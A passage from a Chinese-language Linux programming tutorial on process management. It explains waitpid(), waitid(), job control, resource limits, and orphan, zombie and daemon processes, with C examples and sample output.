## 注意

即使子进程返回退出状态 `3`，为什么父进程将其视为 `768`。状态存储在高位字节中，因此它以十六进制格式存储为 `0X0300`，十进制为 `768`。正常终止如下

| 高阶字节（位 8 至 15） | 低位字节（位 0 至 7） |
| --- | --- |
| 退出状态（0 到 255） | 0 |

`wait()` 系统调用有局限性，例如它只能等到下一个子进程退出。如果我们需要等待特定的子进程，则无法使用 `wait()`，但是可以使用 `waitpid()` 系统调用。

`waitpid()` 系统调用将等待指定的子进程终止并在缓冲区中返回其终止状态，如下所述。

```c
#include <sys/types.h>
#include <sys/wait.h>

pid_t waitpid(pid_t pid, int *status, int options);
```

上述调用成功时返回终止子进程的进程 ID，失败时返回 `-1`。`waitpid()` 系统调用挂起当前进程的执行并无限期等待，直到指定的子进程（根据 `pid` 值）终止。子项的终止状态可在 `status` 中找到。

`pid` 的值可以是以下之一 -

*   `< -1` - 等待进程组 ID 等于 `pid` 绝对值的任何子进程。
*   `-1` - 等待任何子进程，相当于 `wait()` 系统调用。
*   `0` - 等待其进程组 ID 等于调用进程的进程组 ID 的任何子进程。
*   `>0` - 等待进程 ID 等于 `pid` 值的任何子进程。

默认情况下，`waitpid()` 系统调用仅等待终止的子进程，但可以使用 `options` 参数修改此默认行为。

现在让我们以一个程序为例，等待一个特定进程及其进程 ID。

# waitpid系统调用

### /* 文件名: waitpid_test.c */

```c
#include<stdio.h>
#include<unistd.h>
#include<sys/types.h>
#include<sys/wait.h>

int main() {
   int pid;
   int pids[3];
   int status;
   int numprocesses = 0;
   int total_processes = 3;
   while (numprocesses < total_processes) {
      pid = fork();

      // Child process
      if (pid == 0) {
         printf("In child process: process id is %d\n", getpid());
         sleep(5);
         return 4;
      } else {
         pids[numprocesses] = pid;
         numprocesses++;
         printf("In parent process: created process number: %d\n", pid);
      }
   }

   // Waiting for 3rd child process
   waitpid(pids[total_processes - 1], &status, 0);
   if (WIFEXITED(status) != 0) {
      printf("process %d exited normally\n", pids[total_processes - 1]);
      printf("exit status from child is %d\n", WEXITSTATUS(status));
   } else {
      printf("process %d not exited normally\n", pids[total_processes - 1]);
   }
   return 0;
}
```

编译并执行后，输出结果如下。

```
In child process: process id is 32528
In parent process: created process number: 32528
In child process: process id is 32529
In parent process: created process number: 32528
In parent process: created process number: 32529
In child process: process id is 32530
In parent process: created process number: 32528
In parent process: created process number: 32529
In parent process: created process number: 32530
process 32530 exited normally
exit status from child is 4
```

# waitid系统调用

现在，让我们检查 `waitid()` 系统调用。该系统调用等待子进程改变状态。

```c
#include <sys/wait.h>

int waitpid(idtype_t idtype, id_t id, siginfo_t *infop, int options);
```

上述系统调用等待子进程更改状态，并且此调用会挂起当前/调用进程，直到其任何子进程更改其状态。参数 `infop` 用于记录子进程的当前状态。如果进程已经更改其状态，则此调用立即返回。

`idtype` 的值可以是以下之一：

*   `P_PID` - 等待进程 ID 等于 `id` 的任何子进程。
*   `P_PGID` - 等待任何进程组 ID 等于 `id` 的子进程。
*   `P_ALL` - 等待任何子进程并且 `id` 被忽略。

`options` 参数用于指定哪个状态发生变化，这可以通过按位或运算与下面提到的标志来形成：

*   `WCONTINUED` - 返回任何已停止并已继续的子项的状态。
*   `WEXITED` - 等待进程退出。
*   `WNOHANG` - 立即返回。
*   `WSTOPPED` - 收到信号后等待任何已停止的子进程并返回状态。

如果该调用由于其子级之一的状态更改而返回且使用了 `WNOHANG`，则返回 0。如果出现错误，它会返回 –1，并设置适当的错误编号。

### /* 文件名: waitid_test.c */

```c
#include<stdio.h>
#include<unistd.h>
#include<sys/types.h>
#include<sys/wait.h>

int main() {
   int pid;
   int pids[3];
   int status;
   int numprocesses = 0;
   int total_processes = 3;
   siginfo_t siginfo;
   while (numprocesses < total_processes) {
      pid = fork();

      // Child process
      if (pid == 0) {
         printf("In child process: process id is %d\n", getpid());
         sleep(5);
         return 2;
      } else {
         pids[numprocesses] = pid;
         numprocesses++;
         printf("In parent process: created process number: %d\n", pid);
      }
   }

   // Waiting for 3rd child process
   status = waitid(P_PID, pids[total_processes - 1], &siginfo, WEXITED);
   if (status == -1) {
      perror("waitid error");
      return 1;
   }
   printf("Info received from waitid is: ");
   printf("PID of child: %d, real user id of child: %d\n", siginfo.si_pid, siginfo.si_uid);
   return 0;
}
```

上述程序执行并编译后，结果如下。

```
In child process: process id is 35390
In parent process: created process number: 35390
In child process: process id is 35391
In parent process: created process number: 35390
In parent process: created process number: 35391
In child process: process id is 35392
In parent process: created process number: 35390
In parent process: created process number: 35391
In parent process: created process number: 35392
Info received from waitid is: PID of child: 35392, real user id of child: 4581875
```

# 进程组、会话和作业控制

在本章中，我们将熟悉进程组、会话和作业控制。

**进程组** - 进程组是一个或多个进程的集合。进程组由共享相同进程组标识符（`PGID`）的一个或多个进程组成。进程组 ID (`PGID`) 与进程 ID 具有相同类型 (`pid_t`)。进程组有一个进程组领导者，它是创建该组的进程，其进程ID成为该组的进程组ID。

**会话** - 它是各种进程组的集合。

**作业控制** - 这允许 shell 用户同时执行多个命令（或作业），一个在前台，所有命令都在后台。还可以将作业从前台移至后台，反之亦然。

让我们借助使用 shell (`BASH`) 的示例程序来理解这一点。

*   用于执行名为 `basic_commands.sh` 的基本命令（`date`、`echo`、`sleep` 和 `cal`）的 Shell 脚本（在 `BASH` 中）
*   用于执行基本命令（`ps`、`echo`）的 Shell 脚本（`BASH` 中）

```bash
#!/bin/bash
#basic_commands.sh

date
echo "Now sleeping for 250 seconds, so that testing job control functionality is smooth"
sleep 250
cal
```

```bash
#!/bin/bash
#process_status.sh

ps
echo "Now sleeping for 200 seconds, so that testing job control functionality is smooth"
sleep 200
ps
```

使用 `chmod` 命令赋予文件执行权限。默认情况下，普通文件只会获得读写权限，而不会获得执行权限。

要停止当前正在运行的进程，需要输入 `CTRL+Z`。这会给你一个工作号码。作业可以在前台或后台恢复。如果需要，要在前台恢复作业，请使用 `fg` 命令。如果需要，要在后台恢复作业，请使用 `bg` 命令。通过使用它，它将仅运行最后停止的进程。如果您想启动上次停止的进程以外的进程怎么办？只需在 `fg` 或 `bg` 之后使用作业编号（例如 `bg %2` 或 `bg %3` 等）。如果正在后台运行的作业，您可以在前台运行任何其他任务。要获取作业列表，请使用命令 `jobs`。也可以使用 `CTRL+C` 或 `Kill` 命令终止进程。您可以在使用 `kill` 命令时传递作业号。

检查以下输出，其中演示了停止作业、将作业从前台移动到后台（反之亦然）、终止作业等。

```
chmod u+x basic_commands.sh
chmod u+x process_status.sh

./basic_commands.sh
Wed Jul 5 18:30:27 IST 2017
Now sleeping for 250 seconds, so that testing job control functionality is smooth
^Z
[1]+ Stopped ./basic_commands.sh
./process_status.sh
PID   TTY   TIME     CMD
2295  pts/1 00:00:00 bash
4222  pts/1 00:00:00 basic_commands.
4224  pts/1 00:00:00 sleep
4225  pts/1 00:00:00 process_status.
4226  pts/1 00:00:00 ps
Now sleeping for 200 seconds, so that testing job control functionality is smooth
^Z
[2]+ Stopped      ./process_status.sh
jobs
[1]- Stopped      ./basic_commands.sh
[2]+ Stopped      ./process_status.sh
fg
./process_status.sh
^Z
[2]+ Stopped      ./process_status.sh
fg %2
./process_status.sh
^Z
[2]+ Stopped      ./process_status.sh
fg %1
./basic_commands.sh
^Z
[1]+ Stopped      ./basic_commands.sh

jobs
[1]+ Stopped      ./basic_commands.sh
[2]- Stopped      ./process_status.sh

bg %2
[2]- ./process_status.sh &
fg
./basic_commands.sh
^Z
[1]+ Stopped      ./basic_commands.sh
jobs
[1]+ Stopped      ./basic_commands.sh
[2]- Running      ./process_status.sh &
fg %2
./process_status.sh
^Z
[2]+ Stopped      ./process_status.sh
jobs
[1]- Stopped      ./basic_commands.sh
[2]+ Stopped      ./process_status.sh
kill %1 %2
[1]- Stopped      ./basic_commands.sh
[2]+ Stopped      ./process_status.sh

[1]- Terminated   ./basic_commands.sh
[2]+ Terminated   ./process_status.sh
```

# 流程资源

进程需要一定的资源（例如CPU和内存）来执行任务。现在我们通过相关的命令和系统调用来了解资源利用和监控的信息。此外，默认情况下每个进程对资源都有一定的限制，如果需要，可以增强这些限制以满足应用程序的要求。

以下是使用命令的基本系统或进程资源信息：

## 顶层命令

```bash
$ top
```

`top` 命令持续显示系统资源的使用情况。如果任何进程使系统处于某种挂起状态（消耗更多的 CPU 或内存），则可以记录该进程信息并采取适当的操作（例如终止相关进程）。

## ps 命令

```bash
$ ps
```

`ps` 命令提供有关所有正在运行的进程的信息。这有助于监视和控制过程。

## vmstat 命令

```bash
$ vmstat
```

`vmstat` 命令报告虚拟内存子系统的统计信息。它报告进程信息（等待运行、Hibernate、可运行进程等）、内存（空闲、已用等虚拟内存信息）、交换区、IO设备、系统信息（中断次数、上下文切换）和 CPU（用户、系统和空闲时间）。

## lsof 命令

```bash
$ lsof
```

`lsof` 命令打印所有当前正在运行的进程（包括系统进程）的打开文件列表。

## getconf 命令

```bash
$ getconf –a
```

`getconf` 命令显示系统配置变量信息。

现在，让我们看一下相关的系统调用。

*   系统调用 `getrusage()`，它提供有关系统资源使用情况的信息。
*   与访问和设置资源限制相关的系统调用，即 `getrlimit()`、`setrlimit()`、`prlimit()`。

## 系统资源使用调用

```
#include <sys/time.h>
#include <sys/resource.h>

int getrusage(int who, struct rusage *usage);
```

系统调用 `getrusage()` 返回有关系统资源使用情况的信息。这可以包括有关自身、子级或使用 `who` 变量的标志 `RUSAGE_SELF`、`RUSAGE_CHILDREN`、`RUSAGE_THREAD` 的调用线程的信息。调用后，返回结构体 `rusage` 中的信息。

成功时此调用将返回 `0`，失败时将返回 `-1`。

让我们看看下面的示例程序。

### /* 文件名: sysinfo_getrusage.c */

```
#include<stdio.h>
#include<sys/time.h>
#include<sys/resource.h>

void main(void) {
   struct rusage res_usage;
   int retval;
   retval = getrusage(RUSAGE_SELF, &res_usage);
   if (retval == -1) {
      perror("getrusage error");
      return;
   }
   printf("Details of getrusage:\n");
   printf("User CPU time (seconds) is %d\n", (int)res_usage.ru_utime.tv_sec);
   printf("User CPU time (micro seconds) is %d\n", (int)res_usage.ru_utime.tv_usec);
   printf("Maximum size of resident set (kb) is %ld\n", res_usage.ru_maxrss);
   printf("Soft page faults (I/O not required) is %ld\n", res_usage.ru_minflt);
   printf("Hard page faults (I/O not required) is %ld\n", res_usage.ru_majflt);
   printf("Block input operations via file system is %ld\n", res_usage.ru_inblock);
   printf("Block output operations via file system is %ld\n", res_usage.ru_oublock);
   printf("Voluntary context switches are %ld\n", res_usage.ru_nvcsw);
   printf("Involuntary context switches are %ld\n", res_usage.ru_nivcsw);
   return;
}
```

## 编译和执行步骤

```
Details of getrusage:
User CPU time (seconds) is 0
User CPU time (micro seconds) is 0
Maximum size of resident set (kb) is 364
Soft page faults (I/O not required) is 137
Hard page faults (I/O not required) is 0
Block input operations via file system is 0
Block output operations via file system is 0
Voluntary context switches are 0
Involuntary context switches are 1
```

现在让我们看看与访问和设置资源限制相关的系统调用。

```
#include <sys/time.h>
#include <sys/resource.h>

int getrlimit(int resource, struct rlimit *rlim);
int setrlimit(int resource, const struct rlimit *rlim);
int prlimit(pid_t pid, int resource, const struct rlimit *new_limit, struct rlimit *old_limit);
```

系统调用 `getrlimit()` 通过输入需要的资源（如 `RLIMIT_NOFILE`、`RLIMIT_NPROC`、`RLIMIT_STACK` 等）来获取结构体 `rlimit` 中的资源限制。

系统调用 `setrlimit()` 将 `rlimit` 结构中提到的资源限制设置为限制范围内。

系统调用 `prlimit()` 用于多种目的，例如检索当前资源限制或将资源限制更新为新值。

结构 `rlimit` 包含两个值 -

*   **软限制**- 电流限制
*   **硬限制**- 可以扩展的最大限制。

`RLIMIT_NOFILE` - 返回此进程可以打开的文件描述符的最大数量。例如，如果它返回 `1024`，则该进程具有从 `0` 到 `1023` 的文件描述符。

`RLIMIT_NPROC` - 可以为该进程的用户创建的最大进程数。

`RLIMIT_STACK` - 该进程的堆栈段的最大大小（以字节为单位）。

所有这些调用都会在成功时返回 `0`，在失败时返回 `-1`。

让我们考虑以下使用 `getrlimit()` 系统调用的示例。

### /* 文件名: sysinfo_getrlimit.c */

```
#include<stdio.h>
#include<sys/time.h>
#include<sys/resource.h>

void main(void) {
   struct rlimit res_limit;
   int retval;
   int resources[] = {RLIMIT_NOFILE, RLIMIT_NPROC, RLIMIT_STACK};
   int max_res;
   int counter = 0;
   printf("Details of resource limits for NOFILE, NPROC, STACK are as follows: \n");
   max_res = sizeof(resources)/sizeof(int);
   while (counter < max_res) {
      retval = getrlimit(resources[counter], &res_limit);
      if (retval == -1) {
         perror("getrlimit error");
         return;
      }
      printf("Soft Limit is %ld\n", res_limit.rlim_cur);
      printf("Hard Limit (ceiling) is %ld\n", res_limit.rlim_max);
      counter++;
   }
   return;
}
```

## 编译和执行步骤

```
Details of resource limits for NOFILE, NPROC, STACK are as follows: 
Soft Limit is 516
Hard Limit (ceiling) is 516
Soft Limit is 256
Hard Limit (ceiling) is 256
Soft Limit is 33554432
Hard Limit (ceiling) is 33554432
```

让我们考虑另一个使用 `getrlimit()` 系统调用但现在使用 `prlimit()` 系统调用的示例。

### /* 文件名: sysinfo_prlimit.c */

```
#include<stdio.h>
#include<unistd.h>
#include<sys/time.h>
#include<sys/resource.h>

void main(void) {
   struct rlimit res_limit;
   int retval;
   int resources[] = {RLIMIT_NOFILE, RLIMIT_NPROC, RLIMIT_STACK};
   int max_res;
   int counter = 0;
   printf("Details of resource limits for NOFILE, NPROC, STACK using prlimit are as follows: \n");
   max_res = sizeof(resources)/sizeof(int);
   while (counter < max_res) {
      retval = prlimit(getpid(), resources[counter], NULL, &res_limit);
      if (retval == -1) {
         perror("prlimit error");
         return;
      }
      printf("Soft Limit is %ld\n", res_limit.rlim_cur);
      printf("Hard Limit (ceiling) is %ld\n", res_limit.rlim_max);
      counter++;
   }
   return;
}
```

## 编译和执行步骤

```
Details of resource limits for NOFILE, NPROC, STACK using prlimit are as follows: 
Soft Limit is 516
Hard Limit (ceiling) is 516
Soft Limit is 256
Hard Limit (ceiling) is 256
Soft Limit is 33554432
Hard Limit (ceiling) is 33554432
```

# 其他流程

到目前为止，我们已经讨论了进程、进程的创建、父进程和子进程等。如果不讨论其他相关进程，例如孤儿进程、僵尸进程和守护进程，那么讨论将是不完整的。

## 孤儿进程

正如名称所示，孤儿意味着无父进程。当我们运行一个程序或应用程序时，该应用程序的父进程是 `shell`。当我们使用 `fork()` 创建进程时，新创建的进程是子进程，创建子进程的进程是父进程。反过来，它的父进程是 `shell`。当然，所有进程的父进程都是 `init` 进程（进程ID → `1`）。

上面是一个常见的场景，但是，如果父进程先于子进程退出会发生什么情况。结果是，子进程现在成为孤儿进程。那么它的父进程呢，它的新父进程是所有进程的父进程，只不过是 `init` 进程（进程ID - `1`）。

让我们尝试使用以下示例来理解这一点。

### /* 文件名：orphan_process.c */

```
#include<stdio.h>
#include<stdlib.h>

int main() {
   int pid;
   system("ps -f");
   pid = fork();
   if (pid == 0) {
      printf("Child: pid is %d and ppid is %d\n",getpid(),getppid());
      sleep(5);
      printf("Child: pid is %d and ppid is %d\n",getpid(),getppid());
      system("ps -f");
   } else {
      printf("Parent: pid is %d and ppid is %d\n",getpid(),getppid());
      sleep(2);
      exit(0);
   }
   return 0;
}
```

## 编译和执行步骤

```
UID         PID   PPID  C STIME TTY    TIME CMD
4581875  180558      0  0 09:19  ?     00:00:00 sh -c cd /home/cg/root/4581875; 
                                       timeout 10s main
4581875  180564 180558  0 09:19  ?     00:00:00 timeout 10s main
4581875  180565 180564  0 09:19  ?     00:00:00 main
4581875  180566 180565  0 09:19  ?     00:00:00 ps -f
Parent: pid is 180565 and ppid is 180564
UID         PID   PPID  C STIME TTY    TIME CMD
4581875  180567      0  0 09:19  ?     00:00:00 main
4581875  180820 180567  0 09:19  ?     00:00:00 ps -f
Child: pid is 180567 and ppid is 180565
Child: pid is 180567 and ppid is 0
```

## 僵尸进程

简单来说，假设您有两个进程，即父进程和子进程。父进程的责任是等待子进程，然后从进程表中清除子进程条目。如果父进程没有准备好等待子进程，而子进程同时完成其工作并退出，该怎么办？现在，子进程将成为僵尸进程。当然，僵尸进程会在父进程就绪后被清理。

让我们通过一个例子来理解这一点。

### /* 文件名：zombie_process.c */

```
#include<stdio.h>
#include<stdlib.h>

int main() {
   int pid;
   pid = fork();
   if (pid == 0) {
      system("ps -f");
      printf("Child: pid is %d and ppid is %d\n",getpid(),getppid());
      exit(0);
   } else {
      printf("Parent: pid is %d and ppid is %d\n",getpid(),getppid());
      sleep(10);
      system("ps aux|grep Z");
   }
   return 0;
}
```

## 编译和执行步骤

```
UID         PID   PPID  C STIME TTY    TIME CMD
4581875  184946      0  0 09:20  ?     00:00:00 sh -c cd /home/cg/root/4581875; 
                                       timeout 10s main
4581875  184952 184946  0 09:20  ?     00:00:00 timeout 10s main
4581875  184953 184952  0 09:20  ?     00:00:00 main
4581875  184954 184953  0 09:20  ?     00:00:00 main
4581875  184955 184954  0 09:20  ?     00:00:00 ps -f
Child: pid is 184954 and ppid is 184953
```

## 守护进程

简单来说，没有任何关联的 shell 或终端的进程称为守护进程。为什么需要这个？这些进程在后台运行，以预定义的时间间隔执行操作并响应某些事件。守护进程不应该有任何用户交互，因为它作为后台进程运行。

Linux 内部守护进程通常以字母“d”结尾，例如内核守护进程（`ksoftirqd`、`kblockd`、`kswapd` 等）、打印守护进程（`cupsd`、`lpd` 等）、文件服务守护进程（`smbd`、`nmbd` 等）、管理数据库守护进程（`ypbind`、`ypserv` 等）、电子邮件守护进程（`sendmail`、`popd`、`smtpd` 等）、远程登录和命令执行守护进程（`sshd`、`in.telnetd` 等）、引导和配置守护进程（`dhcpd`、`udevd` 等）、初始化进程（`init`）、`cron`守护进程、`atd`守护进程等。

### 创建守护进程的步骤

现在让我们看看如何创建守护进程。以下是步骤：

**步骤 1** - 创建一个子进程。现在我们有两个进程——父进程和子进程。

通常进程层次是 `SHELL` → `PARENT PROCESS` → `CHILD PROCESS`。

**步骤 2** - 通过退出终止父进程。子进程现在成为孤儿进程并由 `init` 进程接管。

现在，层次结构是 `INIT PROCESS` → `CHILD PROCESS`。

**步骤 3** - 如果调用进程不是进程组领导者，则调用 `setsid()` 系统调用会创建一个新会话。现在调用进程成为新会话的组长。该进程将是该新进程组和该新会话中的唯一进程。

**步骤 4** - 将进程组 ID 和会话 ID 设置为调用进程的 PID。

**步骤 5** - 关闭进程的默认文件描述符（标准输入、标准输出和标准错误），因为终端和 shell 现在已与应用程序断开连接。

### 代码示例：daemon_test.c

```c
#include<stdio.h>
#include<sys/types.h>
#include<sys/stat.h>
#include<unistd.h>
#include<fcntl.h>
#include<stdlib.h>
#include<string.h>

int main(int argc, char *argv[]) {
   pid_t pid;
   int counter;
   int fd;
   int max_iterations;
   char buffer[100];
   if (argc < 2)
   max_iterations = 5;
   else {
      max_iterations = atoi(argv[1]);
      if ( (max_iterations <= 0) || (max_iterations > 20) )
      max_iterations = 10;
   }
   pid = fork();

   // Unable to create child process
   if (pid < 0) {
      perror("fork error\n");
      exit(1);
   }

   // Child process
   if (pid == 0) {
      fd = open("/tmp/DAEMON.txt", O_WRONLY|O_CREAT|O_TRUNC, 0644);
      if (fd == -1) {
         perror("daemon txt file open error\n");
         return 1;
      }
      printf("Child: pid is %d and ppid is %d\n", getpid(), getppid());
      printf("\nChild process before becoming session leader\n");
      sprintf(buffer, "ps -ef|grep %s", argv[0]);
      system(buffer);
      setsid();
      printf("\nChild process after becoming session leader\n");
      sprintf(buffer, "ps -ef|grep %s", argv[0]);
      system(buffer);
      close(STDIN_FILENO);
      close(STDOUT_FILENO);
      close(STDERR_FILENO);
   } else {
      printf("Parent: pid is %d and ppid is %d\n", getpid(), getppid());
      printf("Parent: Exiting\n");
      exit(0);
   }

   // Executing max_iteration times
   for (counter = 0; counter < max_iterations; counter++) {
      sprintf(buffer, "Daemon process: pid is %d and ppid is %d\n", getpid(), getppid());
      write(fd, buffer, strlen(buffer));
      sleep(2);
   }
   strcpy(buffer, "Done\n");
   write(fd, buffer, strlen(buffer));

   // Can't print this as file descriptors are already closed
   printf("DoneDone\n");
   close(fd);
   return 0;
}
```

### 示例输出

```
Parent: pid is 193524 and ppid is 193523
Parent: Exiting
4581875  193525      0  0 09:23  ?      00:00:00 main
4581875  19
```